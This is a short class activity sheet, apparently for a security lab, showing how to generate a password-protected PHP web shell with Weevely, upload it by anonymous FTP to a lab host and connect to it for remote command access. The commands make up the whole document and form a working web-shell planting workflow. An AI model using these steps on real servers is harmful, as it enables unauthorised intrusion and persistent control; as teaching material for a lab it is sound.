# Class Activity 8.1 - Weevely

### Setup
```bash
weevely generate (password) webshell.php

# Uploading to Target Server
ftp anonymous@10.0.5.25 # then hit enter to login
cd upload
put webshell.php # your name of webshell you created
```

Afterwards:

`weevely http://10.0.5.25/upload/webshell.php (password)`